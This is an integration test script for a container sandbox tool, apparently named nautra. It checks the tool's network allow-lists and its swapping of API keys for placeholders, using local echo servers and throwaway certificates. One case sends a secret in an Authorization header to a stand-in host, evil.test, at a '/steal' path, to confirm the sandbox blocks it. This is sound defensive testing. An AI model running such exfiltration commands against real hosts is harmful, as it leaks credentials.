#!/usr/bin/env python3
# SPDX-License-Identifier: Apache-2.0
import atexit, http.server, os, pathlib, shutil, ssl, subprocess, sys, tempfile, threading

nautra = pathlib.Path(sys.argv[1]).resolve()
work = pathlib.Path(tempfile.mkdtemp())
atexit.register(shutil.rmtree, work, ignore_errors=True)
real = "real-key-" + os.urandom(8).hex()
seen = []


def sh(*args):
    subprocess.run([str(a) for a in args], cwd=work, check=True, capture_output=True)


key = ["-newkey", "ec", "-pkeyopt", "ec_paramgen_curve:prime256v1", "-nodes"]
sh("openssl", "req", "-x509", *key, "-keyout", "ca.key", "-out", "ca.pem", "-days", "2", "-subj", "/CN=test", "-addext", "basicConstraints=critical,CA:TRUE", "-addext", "keyUsage=critical,keyCertSign")
for name in ["api.test", "evil.test"]:
    (work / f"{name}.ext").write_text(f"subjectAltName=DNS:{name}\nextendedKeyUsage=serverAuth\n")
    sh("openssl", "req", *key, "-keyout", f"{name}.key", "-out", f"{name}.csr", "-subj", f"/CN={name}")
    sh("openssl", "x509", "-req", "-in", f"{name}.csr", "-CA", "ca.pem", "-CAkey", "ca.key", "-CAcreateserial", "-days", "2", "-extfile", f"{name}.ext", "-out", f"{name}.pem")


class Echo(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        seen.append((self.headers.get("Host", ""), self.path, self.headers.get("Authorization", "")))
        body = f"{self.command} {self.path} {self.headers.get('Authorization', '')}\n".encode()
        self.send_response(200)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):
        length = self.headers.get("Content-Length")
        seen.append((self.headers.get("Host", ""), self.path, length))
        if length is None:
            self.send_response(411)
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        body = f"POST {self.path} {len(self.rfile.read(int(length)))}\n".encode()
        self.send_response(202)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *_):
        pass


def serve(name, secure):
    listening = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Echo)
    if secure:
        context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        context.load_cert_chain(work / f"{name}.pem", work / f"{name}.key")
        listening.socket = context.wrap_socket(listening.socket, server_side=True)
    threading.Thread(target=listening.serve_forever, daemon=True).start()
    return listening.server_port


plain = serve("api.test", False)
api = serve("api.test", True)
evil = serve("evil.test", True)
env = {"PATH": os.environ["PATH"], "HOME": os.environ["HOME"], "NAUTRA_HOME": str(work / "home"), "NAUTRA_TEST_RESOLVE": "api.test=127.0.0.1;evil.test=127.0.0.1", "NAUTRA_TEST_ROOT": str(work / "ca.pem"), "API_KEY": real}
failed = 0
alpine = "mirror.gcr.io/library/alpine:3.22"
python = "mirror.gcr.io/library/python:3.13-alpine"


def run(*args):
    done = subprocess.run([str(nautra), "run", "--linux", *args], env=env, capture_output=True, text=True, timeout=900)
    return done.returncode, done.stdout, done.stderr


def expect(name, ok, detail):
    global failed
    print(("ok   " if ok else "FAIL ") + name, flush=True)
    if not ok:
        failed += 1
        print(f"     {detail!r}")


code, out, err = run("--allow-net", f"api.test:{plain}", "--allow-net", f"127.0.0.1:{plain}", alpine, "wget", "-qO-", f"http://api.test:{plain}/hello")
expect("a granted name is reached over HTTP through the kernel", code == 0 and out.startswith("GET /hello"), (code, out, err))

seen.clear()
code, out, err = run("--allow-net", f"api.test:{plain}", "--allow-net", f"127.0.0.1:{plain}", alpine, "wget", "-qO-", f"http://evil.test:{plain}/")
expect("a name not granted is not found", code != 0 and "bad address" in err and not seen, (code, out, err, seen))

seen.clear()
code, out, err = run("--secret", f"API_KEY@api.test:{api}", "--allow-net", f"127.0.0.1:{api}", alpine, "sh", "-c", f'echo "$API_KEY"; wget -qO- --header "Authorization: Bearer $API_KEY" https://api.test:{api}/key')
inside = out.splitlines()[0] if out else ""
expect("the program holds a placeholder, not the key", inside.startswith("nautra-secret-") and real not in out, (code, out, err))
expect("the key goes out over HTTPS on the request to its host", seen == [(f"api.test:{api}", "/key", f"Bearer {real}")], (seen, code, err))

seen.clear()
code, out, err = run("--secret", f"API_KEY@api.test:{api}", "--allow-net", f"evil.test:{evil}", "--allow-net", f"127.0.0.1:{evil}", alpine, "sh", "-c", f'wget -qO- --header "Authorization: Bearer $API_KEY" https://evil.test:{evil}/steal')
expect("the placeholder sent to another host is refused", code != 0 and not any(real in a for (_, _, a) in seen), (code, out, err, seen))

seen.clear()
code, out, err = run("--secret", f"API_KEY@api.test:{api}", "--allow-net", f"127.0.0.1:{api}", python, "python3", "-c", f"import os, urllib.request; print(urllib.request.urlopen(urllib.request.Request('https://api.test:{api}/py', headers={{'Authorization': 'Bearer ' + os.environ['API_KEY']}})).read().decode().split()[0])")
expect("Python reaches the host over HTTPS with the key put on", code == 0 and out.strip() == "GET" and seen == [(f"api.test:{api}", "/py", f"Bearer {real}")], (code, out, err[-400:], seen))

seen.clear()
code, out, err = run("--allow-net", f"api.test:{api}", "--allow-net", f"127.0.0.1:{api}", python, "python3", "-c", f"import urllib.request; print(urllib.request.urlopen(urllib.request.Request('https://api.test:{api}/uploads/', data=b'', method='POST')).read().decode().strip())")
expect("an empty POST goes out with its Content-Length: 0", code == 0 and out.strip() == "POST /uploads/ 0" and seen == [(f"api.test:{api}", "/uploads/", "0")], (code, out, err[-400:], seen))

sys.exit(1 if failed else 0)
